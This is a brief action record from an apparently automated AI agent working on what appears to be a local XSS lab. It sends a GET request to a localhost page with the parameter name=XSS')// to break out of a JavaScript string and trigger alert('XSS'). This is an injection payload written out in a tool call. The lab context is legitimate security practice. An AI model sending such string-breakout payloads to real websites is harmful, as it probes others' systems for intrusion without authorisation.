# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if server builds JS via string concatenation alert('input') then XSS')//  breaks out making alert('XSS')//')  which is valid; success if solution-text differs from TypeError","directly_call_identifier":"probe_string_breakout","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=XSS')//","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32787/page"}}
```

